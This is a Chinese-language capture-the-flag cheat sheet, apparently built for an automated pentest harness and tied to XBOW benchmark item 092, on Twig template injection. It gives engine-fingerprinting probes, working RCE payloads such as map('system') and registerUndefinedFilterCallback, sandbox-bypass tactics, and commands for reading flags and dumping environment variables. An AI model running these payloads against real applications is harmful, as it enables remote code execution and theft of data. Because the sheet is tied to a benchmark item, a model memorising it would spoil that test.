---
source: "harness 自建（XBOW 092 实测 Twig 3.10.3；payload 需按目标版本验证）"
version: "1.0"
category: web
---

# Twig 模板注入：识别与沙箱逃逸

检索词：twig 模板注入 SSTI 沙箱 逃逸 RCE filter map reduce sort registerUndefinedFilterCallback _self.env system

## 先确认是不是 Twig

| 探测 | Twig | Jinja2 |
| --- | --- | --- |
| `{{7*7}}` | `49` | `49` |
| `{{7*'7'}}` | `49`（字符串被转成数字） | `7777777`（字符串重复） |
| 报错文本 | `Twig\Error\...` / `Twig\Sandbox\SecurityError` | `jinja2.exceptions...` |

`{{7*7}}` 不出 `49` 就不是模板注入，别继续试 payload。
参数要 URL 编码（`{` → `%7B`，`*` → `%2A`）。

## 常用 RCE payload（按版本试，先 `id` 再读 flag）

**Twig 1.x**（`_self.env` 还在）：

```
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

**Twig 2.x / 3.x**（过滤器把回调当函数调用，一个一个试，命中就换命令）：

```
{{['id']|filter('system')}}
{{['id']|map('system')}}
{{['id']|sort('system')}}
{{['id']|reduce('system')}}
{{['cat /flag']|map('system')}}
{{['cat /flag.txt']|filter('system')}}
```

`system` 被禁就换 `passthru` / `shell_exec` / `exec`；`filter`/`map`/`sort`/`reduce` 被禁就换下一个。
**每个 payload 只试一次**，被沙箱拒掉（`SecurityError` / "Filter not allowed"）就换下一条，不要原地改写。

## 沙箱开着怎么办

`sandbox` 策略会按白名单放行 filter/function/attribute，这时：

1. 找**没走沙箱的模板**（同一个应用里另一处注入点、错误页、邮件模板），比硬逃沙箱便宜得多。
2. 看沙箱报错点名的对象：被允许的 filter 里如果有 `filter`/`map` 这类"回调型"过滤器，就是上面的打法。
3. 被允许的函数如果有 `include`/`source`，可以读文件：`{{include('/flag')}}`（路径常被限制，失败就换 `/flag.txt`、`/app/flag`）。

## 读 flag 的顺序

`id` 确认能执行之后：`cat /flag` → `cat /flag.txt` → `cat /FLAG.txt` → `ls /` → `env`（flag 常在环境变量里）→
`find / -maxdepth 3 -name "*flag*" 2>/dev/null`。**先看 `ls /`**，别猜路径。

## 判据

- 响应里出现 `uid=` / flag 文本 → 成功。
- 响应里出现 `49` 但不出现命令输出 → 注入成立、执行被拦（沙箱或 disable_functions），换 payload 而不是换注入点。
- 响应把 `{{...}}` 原样吐回来 → 注入点不在模板里，换参数。
